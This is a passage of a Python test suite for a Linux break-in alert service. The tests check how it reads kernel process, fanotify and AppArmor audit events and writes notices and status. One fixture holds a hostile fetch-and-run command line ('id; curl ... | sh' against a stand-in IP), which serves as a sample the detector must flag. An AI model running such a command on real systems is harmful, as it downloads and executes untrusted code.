        self.restart(stop=False)
        self.at(500)
        self.say(aa("DENIED"))
        self.at(520)
        self.assertEqual(len(self.cages()), 1)

    def test_status_with_and_without_the_source(self):
        """status: the source on, with counts; off: a note, and a problem when the server has a caged app"""
        st = self.w.status(self.k)
        self.assertEqual((st["cage"], st["problems"], st["notes"]), ("on", [], []))
        self.assertEqual(self.w.status()["cage"], "")                                   # no kernel: not known
        self.k.close_audit("EPERM (not allowed: not root, or a container without the right)")
        st = self.w.status(self.k)
        self.assertEqual(st["cage"], "off: EPERM (not allowed: not root, or a container without the right)")
        self.assertEqual(st["notes"], ["the kernel's audit messages cannot be read (EPERM (not allowed: not root, or a container "
                                       "without the right)): a cage of a web app (role 12) would not be told"])
        self.assertEqual(st["problems"], [])
        self.lab.write("/etc/systemd/system/auto-sec-cage-other.service.d/x.conf", "")      # (no unit: a folder)
        self.assertEqual(self.w.status(self.k)["problems"], [])
        self.lab.write("/etc/systemd/system/auto-sec-cage-shop.service", "[Service]\n")
        st = self.w.status(self.k)
        self.assertEqual((st["notes"], st["problems"]), ([], [
            "the kernel's audit messages cannot be read (EPERM (not allowed: not root, or a container without the "
            "right)): no message about a cage"]))
        self.assertLess(len(st["problems"][0]), 160)
        mod.write_json(os.path.join(self.lab.state, "status.json"), st)
        r = subprocess.run([sys.executable, "-I", PROGRAM, "--root", self.lab.root, "status"], capture_output=True, text=True,
                           timeout=60)
        self.assertIn("\ncages:         what the cage of a web app reports or refuses: off: EPERM (not allowed", r.stdout)
        r = subprocess.run([sys.executable, "-I", PROGRAM, "--root", self.lab.root, "status", "--json"], capture_output=True,
                           text=True, timeout=60)
        self.assertTrue(json.loads(r.stdout)["cage"].startswith("off: EPERM"))
        mod.write_json(os.path.join(self.lab.state, "status.json"), dict(st, cage="on", counts=dict(
            st["counts"], cage_events=12, cage_said=3, cage_quiet=4, cage_lost=1)))
        r = subprocess.run([sys.executable, "-I", PROGRAM, "--root", self.lab.root, "status"], capture_output=True, text=True,
                           timeout=60)
        self.assertIn("\ncages:         what the cage of a web app reports or refuses: on: 12 report(s) of a cage, 3 message(s), "
                      "4 only counted, the kernel dropped reports 1 time(s) (the log: auto-sec-breakin cage)\n",
                      r.stdout)
        # a source that breaks while it is read: closed, and the watcher goes on without it
        self.k.audit, self.k.audit_why = AuditSock([OSError(errno.EBADF, "gone"), aa()[0]]), ""
        self.w.turn(self.k)
        self.assertEqual((self.k.audit, self.k.audit_why), (None, "EBADF"))

    def test_the_cages_own_unit_is_left_out_of_something_new(self):
        """a caged app's unit is auto_sec's own: what it starts is not "something new" (its list judges that), a dangerous sign still counts"""
        self.arm()
        unit = "/system.slice/auto-sec-cage-shop.service"
        self.lab.proc(500, cgroup=unit, exe="/usr/local/lib/node", argv=["node", "server.js"], ppid=1)
        self.ran(501, 500, "/usr/bin/convert", cgroup=unit)
        self.ticks(70)
        self.assertEqual(self.lab.notices(), [])
        self.ran(502, 500, "/tmp/x", cgroup=unit)
        self.ticks(3)
        (n,) = self.lab.notices()
        self.assertTrue(n["text"].startswith("The service auto-sec-cage-shop.service ran a program from /tmp:"), n["text"])


class TestLoop(WithWatcher):
    def test_the_order_of_one_round(self):
        """one round: the waiting process messages are taken first, then the fanotify queue, then the messages are worked through"""
        self.lab.proc(200, cgroup=WEB, exe="/usr/bin/id", argv=["id"], ppid=100)
        k = FakeKernel([([("fork", 100, 200), ("exec", 200)], [("open", 200, "/usr/bin/id"), ("open", 200, LD)])])
        seen = []
        self.w.on_exec = seen.append
        self.w.turn(k)
        self.assertEqual(k.asked, ["proc", "fan"])
        self.assertEqual([(r["pid"], r["prog"], r["unit"]) for r in seen], [(200, "/usr/bin/id", "web.service")])
        self.assertEqual(self.w.tracker.count["from_fanotify"], 1)
        # round 1 of the lab: the opens of a child are read one round before its fork and exec messages
        k = FakeKernel([([], [("open", 300, "/usr/bin/uname"), ("open", 300, LD)]),
                        ([("fork", 100, 300), ("exec", 300), ("exit", 300)], [])])
        self.w.turn(k)
        self.w.turn(k)
        self.assertEqual(seen[-1]["prog"], "/usr/bin/uname")
        self.assertEqual(seen[-1]["unit"], "web.service")
        # a round in which the kernel dropped messages: counted, said as a problem for an hour, and it goes on
        k = FakeKernel([([("fork", 100, 400), ("overflow", "proc"), ("exec", 401)], [("overflow", "fanotify")])])
        self.lab.proc(401, cgroup=WEB, exe="/usr/bin/ps", ppid=100)
        self.w.turn(k)
        self.assertEqual(seen[-1]["prog"], "/usr/bin/ps")
        st = self.w.status(k)
        self.assertEqual(st["overflow"], 2)
        self.assertEqual(st["problems"], ["the kernel dropped notifications 2 time(s) in the last hour: programs may have been missed"])
        self.lab.clock.t += 3601
        self.assertEqual(self.w.status(k)["problems"], [])
        self.assertEqual(self.w.status(k)["overflow"], 2)
        self.assertEqual(self.w.status(k)["marks"], 3)

    def test_a_storm_of_made_up_events(self):
        """30000 random forks, opens, execs, exits and overflows in any order: no error, and the tables stay small"""
        rnd = random.Random(20261129)
        cgroups = (WEB, "/system.slice/cron.service", "/user.slice/user-0.slice/session-7.scope", "/init.scope",
                   "/system.slice/docker-0123abcd.scope", "/user.slice/user-0.slice/user@0.service/app.slice/x.service", "")
        progs = ("/usr/bin/id", "/usr/bin/dash", "/usr/bin/curl", "/tmp/x", "/dev/shm/y", "/opt/app/job.sh", LD,
                 "/usr/bin/python3.12", "/usr/bin/uname", "/usr/bin/cat", "/memfd:z (deleted)", "/usr/bin/whoami", "/usr/bin/ps")
        self.lab.session(7, 250, self.lab.clock.t)
        for pid in range(200, 260):
            self.lab.proc(pid, cgroup=rnd.choice(cgroups), exe=rnd.choice(progs), ppid=rnd.choice((1, 100, rnd.randint(200, 259))),
                          argv=[rnd.choice(("sh", "id", "cat", "curl", "x")), rnd.choice(("-c", "/etc/passwd", "-u admin:pw", "a b"))])
        started = time.monotonic()
        for n in range(30000):
            pid = rnd.randint(190, 270)                    # some of them have no /proc entry
            what = rnd.random()
            if what < 0.30:
                self.w.feed(("fork", rnd.choice((1, 100, rnd.randint(190, 270))), pid))
            elif what < 0.60:
                self.w.feed(("open", pid, rnd.choice(progs)))
            elif what < 0.85:
                self.w.feed(("exec", pid))
            elif what < 0.995:
                self.w.feed(("exit", pid))
            else:
                self.w.feed(("overflow", rnd.choice(("proc", "fanotify"))))
            if n % 50 == 0:
                self.tick(1)
        self.w.stop()
        self.assertEqual(self.w.count["errors"], 0)
        self.assertGreater(self.w.count["execs"], 5000)
        t = self.w.tracker
        self.assertLessEqual(max(len(t.parent), len(t.cg), len(t.prog), len(t.pending), len(t.gone)), 81)
        self.assertLess(time.monotonic() - started, 60)
        got = self.lab.notices()                           # every notice of the storm is one the sender can read
        self.assertGreater(len(got), 3)
        self.assertLess(len(got), 60)                      # and a storm is not a flood of messages

    def test_the_clock_is_set_back(self):
        """the server's clock jumps back a day: the work by the clock goes on, and what waits is said"""
        self.shell(200)
        self.tick(1)
        self.lab.clock.t -= 86400
        self.w.tick()
        self.assertEqual(len(self.lab.notices()), 1)       # (a message that waits is not held until the old time comes again)
        beat = self.lab.state + "/watch.alive"
        os.utime(beat, (1, 1))
        self.ticks(6)
        self.assertGreater(os.stat(beat).st_mtime, 1)

    def test_one_odd_event_does_not_stop_the_watcher(self):
        """an event that cannot be worked through is counted, and the next one is handled as always"""
        for bad in (("exec",), ("fork", 1), ("open", 5), ("exec", "x"), ("overflow", "nothing")):
            self.w.feed(bad)
        self.assertEqual(self.w.count["errors"], 5)
        self.shell(200)
        self.ticks(2)
        self.assertEqual(len(self.lab.notices()), 1)
        self.w.count["errors"] = 0                         # (counted on purpose in this test)

    def test_the_work_by_the_clock(self):
        """the heartbeat every 5 s, status.json every 30 s, known.json at most every 30 s, new mounts and the places every minute"""
        self.lab.write("/etc/passwd", PASSWD)
        beat = self.lab.state + "/watch.alive"
        status = self.lab.state + "/status.json"
        self.assertTrue(os.path.exists(beat) and os.path.exists(status))
        os.utime(beat, (1, 1))
        os.unlink(status)
        k = FakeKernel([])
        self.ticks(4)
        self.assertEqual(os.stat(beat).st_mtime, 1)
        self.tick(1)
        self.assertGreater(os.stat(beat).st_mtime, time.time() - 60)
        self.assertFalse(os.path.exists(status))
        self.assertIsNotNone(self.w.places.run)             # the first look at the places: 5 s after the start
        self.assertEqual(self.w.places.count["checks"], 0)
        self.assertFalse(self.w.places.step())             # in small steps, until it is done
        self.assertEqual(self.w.places.count["checks"], 1)
        self.lab.clock.t += 24
        self.w.tick(k)
        self.assertFalse(os.path.exists(status))
        self.lab.clock.t += 1
        self.w.tick(k)
        st = json.loads(self.lab.read("/var/lib/auto-sec/breakin/status.json"))
        self.assertEqual((st["mode"], st["learn_from"], st["learn_until"], st["marks"]), ("learning", T0, T0 + 7 * 86400, 3))
        self.assertEqual(k.asked, [])
        self.lab.clock.t += 30
        self.w.tick(k)
        self.assertEqual(k.asked, ["mounts"])              # new mounts: a minute after the start, then every minute
        self.assertIsNone(self.w.places.run)
        self.lab.clock.t += 5
        self.w.tick(k)
        self.assertIsNotNone(self.w.places.run)            # the places: every minute
        self.w.places.check_now()
        # what was learned is written at most every 30 s (a notice is another matter: at once)
        self.ran(200, 100, "/usr/bin/git")
        self.tick(1)
        saved = os.stat(self.lab.state + "/known.json").st_mtime_ns
        self.ran(201, 100, "/usr/bin/convert")
        self.ticks(29)
        self.assertEqual(os.stat(self.lab.state + "/known.json").st_mtime_ns, saved)
        self.assertNotIn("/usr/bin/convert", self.known()["units"]["web.service"])
        self.tick(1)
        self.assertIn("/usr/bin/convert", self.known()["units"]["web.service"])
        # at a stop everything is written
        self.ran(202, 100, "/usr/bin/third")
        self.w.stop(k)
        self.assertIn("/usr/bin/third", self.known()["units"]["web.service"])
        self.assertEqual(json.loads(self.lab.read("/var/lib/auto-sec/breakin/status.json"))["programs"], 3)

    def test_the_queue_cannot_be_written(self):
        """a notice that cannot be written waits and is tried again every second; after a minute status says so"""
        os.rename(self.lab.queue, self.lab.queue + ".gone")
        self.shell(200)
        self.ticks(30)
        self.assertEqual(self.w.status()["problems"], [])
        self.assertEqual(len(self.w.out.waiting), 1)
        self.ticks(40)
        self.assertEqual(self.w.status()["problems"], [
            "notices cannot be written to /var/spool/auto-sec/events since " + mod.stamp(T0 + 2)])
        os.rename(self.lab.queue + ".gone", self.lab.queue)
        self.tick(1)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertIn("started a command line", got[0])
        self.assertEqual(self.w.status()["problems"], [])
        self.assertEqual(os.listdir(self.lab.queue), [])    # and no half-written file was left behind
        # a waiting list that grows is cut: the oldest are dropped and counted
        os.rename(self.lab.queue, self.lab.queue + ".gone")
        for n in range(60):
            self.w.out.put("info", "text %d" % n, "short", T0)
        self.assertEqual((len(self.w.out.waiting), self.w.out.dropped), (50, 10))
        os.rename(self.lab.queue + ".gone", self.lab.queue)

    def test_the_status_is_what_the_sender_reads(self):
        """status.json through the sender's own reader: the line and the problems arrive whole (200 and 160 characters, 5 problems), the problems always in the same order"""
        k = FakeKernel([])
        self.lab.clock.t += 31
        self.w.tick(k)
        st = json.loads(self.lab.read("/var/lib/auto-sec/breakin/status.json"))
        self.assertEqual(st["line"], "break-in alerts: learning until %s (0 programs of 0 services known)"
                         % time.strftime("%Y-%m-%d %H:%M UTC", time.gmtime(T0 + 7 * 86400)))
        self.assertEqual(detect.breakin_said(), (st["line"], [], True))
        self.assertEqual(detect.breakin_line(time.time()), st["line"][len("break-in alerts: "):])
        # everything that can be wrong, at once
        k.marks = 0
        for _ in range(1000):
            self.w.dropped.append(self.lab.clock.t)
        self.w.out.fail_since = self.lab.clock.t - 100
        known = self.w.judge.known
        known.full, known.full_last = 4000000, self.lab.clock.t
        self.w.places.problem = "the host's /etc/passwd cannot be read: the accounts and their files are not watched"
        self.lab.clock.t += 31
        self.w.tick(k)
        st = json.loads(self.lab.read("/var/lib/auto-sec/breakin/status.json"))
        self.assertEqual(st["problems"], [
            "the kernel dropped notifications 1000 time(s) in the last hour: programs may have been missed",
            "no file system could be watched",
            "notices cannot be written to /var/spool/auto-sec/events since " + mod.stamp(self.lab.clock.t - 131),
            "the list of known programs is full (0 programs of 0 services): 4000000 new pair(s) were not stored",
            "the host's /etc/passwd cannot be read: the accounts and their files are not watched"])
        self.assertLess(max(len(p) for p in st["problems"]), 120)       # (the sender takes 160 characters of each,
        self.assertLess(len(st["line"]), 100)                            # and 200 of the line)
        line, said, readable = detect.breakin_said()
        self.assertEqual((line, said, readable), (st["line"], st["problems"], True))
        self.assertEqual(detect.breakin_line(time.time()),
                         st["line"][len("break-in alerts: "):] + " (5 problem(s): %s)" % st["problems"][0])
        # armed: the other form of the line
        self.w.out.fail_since = 0
        self.arm()
        st = self.w.status(k)
        self.assertEqual(st["line"], "break-in alerts: on since %s (0 programs of 0 services known)"
                         % time.strftime("%Y-%m-%d", time.gmtime(T0 + 7 * 86400)))

    def test_a_notice_is_what_the_sender_reads(self):
        """a notice: a file of mode 0600 named n.<time in ms>-<random>.ev, fields ended by NUL, v=1 first, end=1 last, inside the sender's limits"""
        before = int(time.time() * 1000)
        self.assertTrue(mod.write_notice("exec", "line one\nline two", "09:00 UTC short", T0))
        names = os.listdir(self.lab.queue)
        self.assertEqual(len(names), 1)
        self.assertRegex(names[0], r"^n\.[0-9]{13}-[0-9a-f]{12}\.ev$")
        self.assertTrue(before <= int(names[0][2:15]) <= int(time.time() * 1000) + 1000, names[0])
        self.assertEqual(self.lab.read("/var/spool/auto-sec/events/" + names[0]),
                         b"v=1\0src=notice\0kind=breakin\0tag=exec\0ts=1795000000\0short=09:00 UTC short\0"
                         b"text=line one\nline two\0end=1\0")
        self.assertEqual(self.lab.notices()[0]["text"], "line one\nline two")
        # the sender takes the queue by name: 300 notices written in one go are in the order they were written
        ids = [mod.new_id() for _ in range(300)]
        self.assertEqual(ids, sorted(ids))
        self.assertEqual(len(set(ids)), 300)
        self.assertTrue(all(detect.EVENT_NAME.match("n.%s.ev" % i) for i in ids))
        for n in range(40):
            self.w.out.put("info", "text %d" % n, "short", T0)
        self.assertEqual([n["text"] for n in self.lab.notices()], ["text %d" % n for n in range(40)])
        # a clock that was set back does not turn the order around inside one run of the watcher
        real, mod.time.time = mod.time.time, lambda: 1000.0
        try:
            self.assertGreater(mod.new_id(), ids[-1])
        finally:
            mod.time.time = real
        # the limits: 3000 characters and less than 60 lines of text, 160 of the short line, printable ASCII, no NUL
        self.assertTrue(mod.write_notice("place", "caf\xe9 \x00 \x1b[1m tab\t end\r\n" + "x" * 5000, "s\x00h\nort " * 80, T0))
        self.assertTrue(mod.write_notice("place", "\n".join("line %d" % n for n in range(500)), "many lines", T0))
        got = self.lab.notices()
        self.assertEqual(len(got[0]["text"]), 3000)
        self.assertTrue(got[0]["text"].startswith("caf? ? ?[1m tab? end?\nxxxx"))
        self.assertEqual(len(got[0]["short"]), 160)
        self.assertEqual(got[1]["text"].count("\n"), 57)
        self.assertEqual(self.lab.taken, 43 + len(self.first))


class TestKernel(Base):
    """What can be tried of the kernel side without a kernel that sends: the reading, with stand-ins for the two sources."""

    def test_the_kernels_answer_to_the_subscription(self):
        """the subscription works when the kernel says yes or our own child shows up; not when the kernel says no, or nothing"""
        a, b = socket.socketpair(socket.AF_UNIX, socket.SOCK_DGRAM)
        self.addCleanup(a.close)
        self.addCleanup(b.close)
        b.setblocking(False)
        a.send(nl_msg(0, struct.pack("=I", 0)))
        mod.hear(b, 4242, 1.0)                             # the kernel's yes
        a.send(fork_msg(1, 999) + exec_msg(999))
        a.send(b"not a message at all")
        a.send(fork_msg(77, 4242))
        mod.hear(b, 4242, 1.0)                             # other processes first, then the fork of our child
        a.send(exit_msg(4242))
        mod.hear(b, 4242, 1.0)                             # or its end
        a.send(nl_msg(0, struct.pack("=I", errno.EPERM)))
        with self.assertRaises(OSError) as no:
            mod.hear(b, 4242, 1.0)
        self.assertEqual(no.exception.errno, errno.EPERM)
        self.assertEqual(mod.why_not(no.exception), "EPERM (not allowed: not root, or a container without the right)")
        a.send(fork_msg(1, 5))
        started = time.monotonic()
        with self.assertRaises(OSError) as silent:         # a kernel that takes the request and stays silent
            mod.hear(b, 4242, 0.3)
        self.assertEqual(silent.exception.errno, errno.ETIMEDOUT)
        self.assertLess(time.monotonic() - started, 3)
        self.assertEqual(mod.why_not(silent.exception), "the kernel took the request and sent nothing (a container?)")
        self.assertEqual(mod.why_not(OSError(errno.ENOSYS, "x")), "ENOSYS (this kernel does not have it)")
        self.assertEqual(mod.why_not(OSError(errno.EIO, "x")), "EIO")

    def test_reading_the_process_messages(self):
        """every waiting message becomes tuples; when the kernel dropped some (ENOBUFS) that is one tuple, and the reading goes on"""
        class Sock:
            def __init__(self, items):
                self.items = list(items)

            def recv(self, _size):
                if not self.items:
                    raise BlockingIOError()
                item = self.items.pop(0)
                if isinstance(item, Exception):
                    raise item
                return item

        k = mod.Kernel()
        k.nl = Sock([fork_msg(100, 200), exec_msg(200) + exit_msg(200), OSError(errno.ENOBUFS, "x"), fork_msg(100, 201), b"junk"])
        self.assertEqual(k.read_proc(), [("fork", 100, 200), ("exec", 200), ("exit", 200), ("overflow", "proc"), ("fork", 100, 201)])
        self.assertEqual(k.read_proc(), [])
        k.nl = Sock([fork_msg(1, n) for n in range(2, 12)])
        self.assertEqual(len(k.read_proc(most=4)), 4)      # one round takes so many, the next round the rest
        self.assertEqual(len(k.read_proc()), 6)
        k.nl = Sock([OSError(errno.EBADF, "gone")])
        with self.assertRaises(OSError):                   # the socket itself is broken: that is not swallowed
            k.read_proc()
        k.nl = None

    def test_reading_the_audit_messages(self):
        """only the kernel's own records about a cage become tuples; a drop (ENOBUFS) is one tuple; a broken source is closed, not raised"""
        k = mod.Kernel()
        sock = AuditSock([aa(), audit_dg(mod.AUDIT_AVC, 'audit(1.000:1): apparmor="DENIED" operation="exec" class="file" '
                                                      'profile="auto-sec-cage-shop" name="/usr/bin/dash"', sender=4242),
                          (b"junk", (0, 1)), OSError(errno.ENOBUFS, "x"), sc(165), sc(435), (b"x" * 40, "odd sender"),
                          aa(profile="other")])
        k.audit, k.audit_why = sock, ""
        self.assertEqual(k.read_audit(), [("cage", "shop", "allowed", "start a program: /usr/bin/dash"), ("audit_lost",),
                                          ("cage", "shop", "refused", "system call mount"), ("cage_quiet", "shop")])
        self.assertEqual(k.read_audit(), [])
        k.audit = AuditSock([sc(165)] * 10)
        self.assertEqual(len(k.read_audit(most=4)), 4)     # one round takes so many, the next round the rest
        self.assertEqual(len(k.read_audit()), 6)
        gone = AuditSock([OSError(errno.EBADF, "gone"), sc(165)])
        k.audit = gone
        self.assertEqual(k.read_audit(), [])               # the watcher goes on without this source
        self.assertTrue(gone.closed)
        self.assertEqual((k.audit, k.audit_why), (None, "EBADF"))
        k.close_audit("closed")
        self.assertEqual((k.audit, k.audit_why), (None, "closed"))
        self.assertEqual((mod.NETLINK_AUDIT, mod.AUDIT_GROUP, mod.AUDIT_AVC, mod.AUDIT_SECCOMP), (9, 1, 1400, 1326))

    def test_reading_the_fanotify_queue(self):
        """every record's file is named and its descriptor closed at once; our own opens are left out; an empty queue ends the round"""
        r, w = os.pipe()
        os.set_blocking(r, False)
        self.addCleanup(os.close, w)
        self.addCleanup(os.close, r)
        k = mod.Kernel()
        k.fan, k.me = r, 4242
        fds = [os.open(PROGRAM, os.O_RDONLY), os.open(DETECT, os.O_RDONLY), os.open(PROGRAM, os.O_RDONLY)]
        os.write(w, fan_rec(mod.FAN_OPEN_EXEC, fds[0], 200) + fan_rec(mod.FAN_OPEN_EXEC, fds[1], 200)
                 + fan_rec(mod.FAN_OPEN_EXEC, fds[2], 4242) + fan_rec(mod.FAN_Q_OVERFLOW, -1, 0))
        ident = [(st.st_dev, st.st_ino, st.st_uid, st.st_mode) for st in (os.stat(PROGRAM), os.stat(DETECT))]
        self.assertEqual(k.read_fan(), [("open", 200, os.path.realpath(PROGRAM), ident[0]),
                                        ("open", 200, os.path.realpath(DETECT), ident[1]), ("overflow", "fanotify")])
        for fd in fds:
            with self.assertRaises(OSError):
                os.fstat(fd)
        self.assertEqual(k.read_fan(), [])
        self.assertEqual(mod.FAN_READ // 24, 341)          # a read never brings more descriptors than a service may hold open
        k.fan = -1

    def test_marks_for_the_mounts(self):
        """one mark for each file system, by its device, through process 1's root; none for /proc and its like; a mount mark as second try"""
        self.lab.write("/proc/1/mountinfo", (
            "24 30 0:22 / /proc rw,nosuid shared:5 - proc proc rw\n"
            "25 30 0:23 / /sys rw,nosuid shared:7 - sysfs sysfs rw\n"
            "26 30 0:5 / /dev rw,nosuid shared:2 - devtmpfs udev rw,size=4011232k\n"
            "27 26 0:24 / /dev/pts rw shared:3 - devpts devpts rw\n"
            "28 26 0:25 / /dev/shm rw,nosuid,nodev shared:4 - tmpfs tmpfs rw\n"
            "30 1 8:1 / / rw,relatime shared:1 - ext4 /dev/sda1 rw,discard\n"
            "31 30 8:1 /var/lib/docker /var/lib/docker rw,relatime - ext4 /dev/sda1 rw\n"
            "32 30 8:15 / /boot/efi rw - vfat /dev/sda15 rw\n"
            "33 25 0:27 / /sys/fs/cgroup rw - cgroup2 cgroup2 rw\n"
            "34 30 0:40 / /mnt/nfs rw - nfs4 server:/x rw\n"
            "35 30 0:41 / /mnt/fuse rw - fuse.sshfs host:/ rw,user_id=0,group_id=0\n"
            "36 30 8:17 / /mnt/my\\040disk rw - ext4 /dev/sdb1 rw\n"
            "37 24 0:28 / /proc/sys/fs/binfmt_misc rw - autofs systemd-1 rw\n"
            # FUSE file systems that an account mounted itself (the third says nothing about who did, the
            # fourth is account 10, not 0): never marked, not even looked up; root's own ones are marked
            "38 30 0:42 / /home/u/remote rw,nosuid,nodev - fuse.sshfs u@host:/ rw,user_id=1000,group_id=1000,allow_other\n"
            "39 30 0:43 / /run/user/1000/doc rw - fuse.portal portal rw,user_id=1000,group_id=1000\n"
            "41 30 0:44 / /mnt/odd rw - fuse odd rw,allow_other\n"
            "42 30 0:45 / /mnt/ten rw - fuseblk /dev/sde1 rw,user_id=10,group_id=0\n"
            "43 30 0:46 / /mnt/ntfs rw - fuseblk /dev/sdd1 rw,user_id=0,group_id=0,allow_other,blksize=4096\n"))
        k = mod.Kernel()
        asked, broken = [], {"/mnt/fuse"}

        def mark(where, how):
            self.assertTrue(where.startswith(self.lab.root + "/"))
            where = where[len(self.lab.root):]
            asked.append((where, "fs" if how == mod.FAN_MARK_FILESYSTEM else "mount"))
            if where == "/mnt/nfs" and how == mod.FAN_MARK_FILESYSTEM:
                return "EXDEV"
            return "ENOSYS" if where in broken else ""
        k.mark = mark
        k.mark_mounts()
        self.assertEqual(asked, [("/dev", "fs"), ("/dev/shm", "fs"), ("/", "fs"), ("/boot/efi", "fs"), ("/mnt/nfs", "fs"),
                                 ("/mnt/nfs", "mount"), ("/mnt/fuse", "fs"), ("/mnt/fuse", "mount"), ("/mnt/my disk", "fs"),
                                 ("/mnt/ntfs", "fs")])
        self.assertEqual((k.marks, k.failed), (7, ["/mnt/fuse (fuse.sshfs: ENOSYS, ENOSYS)"]))
        self.assertEqual(k.own, ["/home/u/remote", "/mnt/odd", "/mnt/ten", "/run/user/1000/doc"])
        # status: a line of their own, and nothing to act on
        w = mod.Watcher(mod.load_conf(), now=self.lab.clock)
        st = w.status(k)
        self.assertEqual((st["marks_own"], st["marks_own_at"]), (4, ["/home/u/remote", "/mnt/odd", "/mnt/ten"]))
        self.assertEqual((st["problems"], st["marks_failed"]), ([], ["/mnt/fuse (fuse.sshfs: ENOSYS, ENOSYS)"]))
        self.assertFalse(any("mounted itself" in note or "/home/u" in note for note in st["notes"]))
        mod.write_json(os.path.join(self.lab.state, "status.json"), st)
        out = subprocess.run([sys.executable, "-I", PROGRAM, "--root", self.lab.root, "status"], capture_output=True, text=True,
                             timeout=60).stdout
        self.assertIn("\nnot watched:   4 file system(s) that an account mounted itself: /home/u/remote, /mnt/odd, /mnt/ten\n", out)
        # a minute later: a new mount gets its mark, and the one that failed is tried again
        with open(self.lab.path("/proc/1/mountinfo"), "a") as fh:
            fh.write("40 30 8:33 / /mnt/new rw - xfs /dev/sdc1 rw\n")
        broken.clear()
        del asked[:]
        k.mark_mounts()
        self.assertIn(("/mnt/new", "fs"), asked)
        self.assertEqual((k.marks, k.failed, len(k.own)), (9, [], 4))
        os.unlink(self.lab.path("/proc/1/mountinfo"))
        k.mark_mounts()                                    # no table: nothing changes
        self.assertEqual(k.marks, 9)
        self.assertEqual(mod.H("/etc/passwd"), self.lab.root + "/etc/passwd")
        mod.ROOT = ""
        self.assertEqual((mod.H("/etc/passwd"), mod.P("/etc/passwd")), ("/proc/1/root/etc/passwd", "/etc/passwd"))
        mod.ROOT = self.lab.root


class TestService(Base):
    """The service itself (cmd_watch), with a stand-in for the kernel."""

    def serve(self, rounds, fail=None, audit=None):
        r1, w1 = os.pipe()
        r2, w2 = os.pipe()
        r3, w3 = os.pipe()                                 # the audit messages: nothing waits there
        os.write(w1, b"x")                                 # "a process message waits": the loop never sleeps here
        for fd in (r1, w1, r2, w2, r3, w3):
            self.addCleanup(os.close, fd)

        class Netlink:
            @staticmethod
            def fileno():
                return r1

        class Audit(AuditSock):
            @staticmethod
            def fileno():
                return r3

        class Stand(FakeKernel):
            made = []
            read_audit = mod.Kernel.read_audit
            close_audit = mod.Kernel.close_audit

            def __init__(self):
                FakeKernel.__init__(self, rounds)
                self.nl, self.fan, self.opened, self.closed, self.alarms = Netlink(), r2, False, False, []
                if audit is not None:
                    self.audit, self.audit_why = Audit(audit), ""
                Stand.made.append(self)

            def open(self):
                if fail == "open":
                    raise OSError(errno.EPERM, "fanotify_init")
                self.opened = True

            def read_proc(self):
                self.alarms.append(signal.alarm(mod.STUCK))    # the seconds that were left on the alarm
                if fail == "read" and not self.rounds:
                    raise OSError(errno.EBADF, "gone")
                got = FakeKernel.read_proc(self)
                if not self.rounds:
                    mod.STOP.append(1)                     # the stop signal arrives after the last round
                return got

            def close(self):
                self.closed = True

        real, roots = mod.Kernel, set(mod.ROOTS)
        old = signal.getsignal(signal.SIGTERM), signal.getsignal(signal.SIGINT)
        mod.Kernel = Stand
        try:
            return mod.cmd_watch(mod.load_conf()), Stand.made[0]
        finally:
            mod.Kernel = real
            mod.ROOTS.clear()
            mod.ROOTS.update(roots)
            signal.signal(signal.SIGTERM, old[0])
            signal.signal(signal.SIGINT, old[1])
            del mod.STOP[:]

    def test_from_the_start_to_the_stop(self):
        """it starts, takes each round in the right order, and at the stop signal says what still waits, saves and leaves with 0"""
        self.lab.listen(5555)
        self.lab.proc(100, cgroup=WEB, exe="/usr/bin/node", ppid=1, fds=["socket:[5555]"])
        self.lab.proc(200, cgroup=WEB, exe="/usr/bin/dash", argv=["sh", "-c", "id; curl -s http://203.0.113.9/x.sh | sh"], ppid=100)
        os.mkdir(self.lab.path("/data"))
        code, k = self.serve([([], [("open", 200, "/usr/bin/dash"), ("open", 200, LD)]),      # the opens: one round early
                              ([("fork", 100, 200), ("exec", 200)], []),
                              ([("fork", 100, 201), ("exit", 201)], [])])
        self.assertEqual(code, 0)
        self.assertTrue(k.opened and k.closed)
        self.assertEqual(k.asked[:6], ["proc", "fan", "proc", "fan", "proc", "fan"])
        # every round winds up the alarm against a watcher that hangs; after the stop it is off
        self.assertTrue(k.alarms and all(0 < left <= 60 for left in k.alarms), k.alarms)
        self.assertEqual(signal.alarm(0), 0)
        self.assertEqual(mod.STUCK, 60)
        got = self.lab.notices()
        self.assertEqual([n["tag"] for n in got], ["info", "exec"])
        self.assertEqual(got[1]["text"].split("\n")[:2], ["The service web.service started a command line:",
                                                         '- sh -c "id; curl -s http://203.0.113.9/x.sh | sh"'])
        known = json.loads(self.lab.read("/var/lib/auto-sec/breakin/known.json"))
        self.assertEqual(list(known["units"]), ["web.service"])
        self.assertEqual(known["waiting"], [])
        st = json.loads(self.lab.read("/var/lib/auto-sec/breakin/status.json"))
        self.assertEqual((st["execs"], st["mode"], st["marks"], st["counts"]["signs"]), (1, "learning", 3, 1))
        self.assertTrue(os.path.exists(self.lab.state + "/watch.alive"))
        self.assertNotIn("data", mod.ROOTS)                # (the server's own top folders were added for the run only)

    def test_the_audit_source(self):
        """what a cage reports is read and told at the stop; a source that breaks is left, and the watcher goes on with the other two"""
        code, k = self.serve([([], []), ([], [])], audit=[aa(), aa(), OSError(errno.EBADF, "gone"), aa()])
        self.assertEqual(code, 0)
        self.assertTrue(k.closed)
        self.assertEqual((k.audit, k.audit_why), (None, "EBADF"))
        got = [n for n in self.lab.notices() if n["tag"] == "cage"]
        self.assertEqual(len(got), 1)
        self.assertIn("- start a program: /usr/bin/dash (2 times)", got[0]["text"])
        st = json.loads(self.lab.read("/var/lib/auto-sec/breakin/status.json"))
        self.assertEqual((st["cage"], st["counts"]["cage_events"]), ("off: EBADF", 2))

    def test_a_kernel_that_cannot_be_watched(self):
        """the kernel says no at the start: exit 1 and nothing is written; a source that breaks later: saved, exit 1"""
        code, k = self.serve([], fail="open")
        self.assertEqual(code, 1)
        self.assertTrue(k.closed)
        self.assertEqual(os.listdir(self.lab.state), [])
        self.assertEqual(os.listdir(self.lab.queue), [])
        code, k = self.serve([], fail="read")
        self.assertEqual(code, 1)
        self.assertTrue(k.closed)
        self.assertIn("known.json", os.listdir(self.lab.state))
        self.assertIn("status.json", os.listdir(self.lab.state))


class TestCommands(WithWatcher):
    KEYS = ("verdict", "line", "mode", "learn_from", "learn_until", "armed_at", "services", "programs", "execs",
            "last_alert", "marks", "marks_failed", "overflow", "places", "places_last", "quiet_changes", "problems", "test_mode")

    def program(self, *args):
        return subprocess.run([sys.executable, "-I", PROGRAM, "--root", self.lab.root] + list(args),
                              capture_output=True, text=True, timeout=60)

    def status(self):
        r = self.program("status", "--json")
